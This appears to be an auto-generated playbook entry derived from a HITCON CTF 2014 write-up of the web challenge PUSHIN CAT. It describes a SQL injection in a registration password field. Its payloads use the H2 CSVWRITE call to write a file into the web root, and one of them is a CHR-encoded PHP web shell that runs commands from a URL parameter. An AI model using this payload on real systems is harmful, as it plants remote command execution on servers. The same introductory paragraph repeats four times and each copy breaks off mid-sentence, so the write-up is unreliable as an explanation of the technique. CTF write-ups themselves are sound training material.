# HITCON CTF 2014: PUSHIN CAT

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ACBF7305BDEC4360`
> Repository: ctfs/write-ups-2014
> Original path: hitcon-ctf-2014/pushin-cat/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/hitcon-ctf-2014/pushin-cat/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Hitcon CTF 2014
**Difficulty:** 

## Description

Basically PUSHIN CAT offers only three functionalities: login, registration and the deceptive “Get flag”. The last one tells us “You are not admin from X”, where X is our IP address. The displayed IP address quickly leads down a wrong route because trying to forge a local IP address (e.g. 127.0.0.1) with HTTP headers does not work. However, the registration page seems to be vulnerable to a very basic SQL injection vulnerability, as it responds with a “Query Error” to a single quote in the password field (the detail of the error message seems to have increased since we solved the challenge, so now you even get the surrounding query). Even without seeing the query, one can easily guess that it

## Concept

Basically PUSHIN CAT offers only three functionalities: login, registration and the deceptive “Get flag”. The last one tells us “You are not admin from X”, where X is our IP address. The displayed IP address quickly leads down a wrong route because trying to forge a local IP address (e.g. 127.0.0.1) with HTTP headers does not work. However, the registration page seems to be vulnerable to a very basic SQL injection vulnerability, as it responds with a “Query Error” to a single quote in the password field (the detail of the error message seems to have increased since we solved the challenge, so now you even get the surrounding query). Even without seeing the query, one can easily guess that it

## Objective

Reproduce the documented solution for HITCON CTF 2014: PUSHIN CAT and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)

## Tools

file

## Phases

### analysis: Write-up

Basically PUSHIN CAT offers only three functionalities: login, registration and the deceptive “Get flag”. The last one tells us “You are not admin from X”, where X is our IP address. The displayed IP address quickly leads down a wrong route because trying to forge a local IP address (e.g. 127.0.0.1) with HTTP headers does not work. However, the registration page seems to be vulnerable to a very basic SQL injection vulnerability, as it responds with a “Query Error” to a single quote in the passwo

Documented artifact:
INSERT INTO [something...] VALUES ([some fields], 'INJECTION IN PW', 'IP')

**Expected:** foo','');CALL CSVWRITE('/var/www/html/shell.php', 'SELECT 1')-- -
...
foo','');CALL CSVWRITE('/var/www/html/shell.php', 'SELECT CHR(60)||CHR(63)||CHR(112)||CHR(104)||CHR(112)||CHR(32)||CHR(115)||CHR(121)||CHR(115)||CHR(116)||CHR(101)||CHR(109)||CHR(40)||CHR(36)||CHR(95)||CHR(71)||CHR(69)||CHR(84)||CHR(91)||CHR(48)||CHR(93)||CHR(41)||CHR(59)||CHR(32)||CHR(63)||CHR(62)')-- -

### analysis: Write-up (command 2)

Basically PUSHIN CAT offers only three functionalities: login, registration and the deceptive “Get flag”. The last one tells us “You are not admin from X”, where X is our IP address. The displayed IP address quickly leads down a wrong route because trying to forge a local IP address (e.g. 127.0.0.1) with HTTP headers does not work. However, the registration page seems to be vulnerable to a very basic SQL injection vulnerability, as it responds with a “Query Error” to a single quote in the passwo

Documented artifact:
INSERT INTO users (role, username, password, ip) VALUES ('user', $username, $pw (INJECTION HERE), $ip)

**Expected:** foo','');CALL CSVWRITE('/var/www/html/shell.php', 'SELECT 1')-- -
...
foo','');CALL CSVWRITE('/var/www/html/shell.php', 'SELECT CHR(60)||CHR(63)||CHR(112)||CHR(104)||CHR(112)||CHR(32)||CHR(115)||CHR(121)||CHR(115)||CHR(116)||CHR(101)||CHR(109)||CHR(40)||CHR(36)||CHR(95)||CHR(71)||CHR(69)||CHR(84)||CHR(91)||CHR(48)||CHR(93)||CHR(41)||CHR(59)||CHR(32)||CHR(63)||CHR(62)')-- -

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `hitcon-ctf-2014/pushin-cat/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/hitcon-ctf-2014/pushin-cat/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
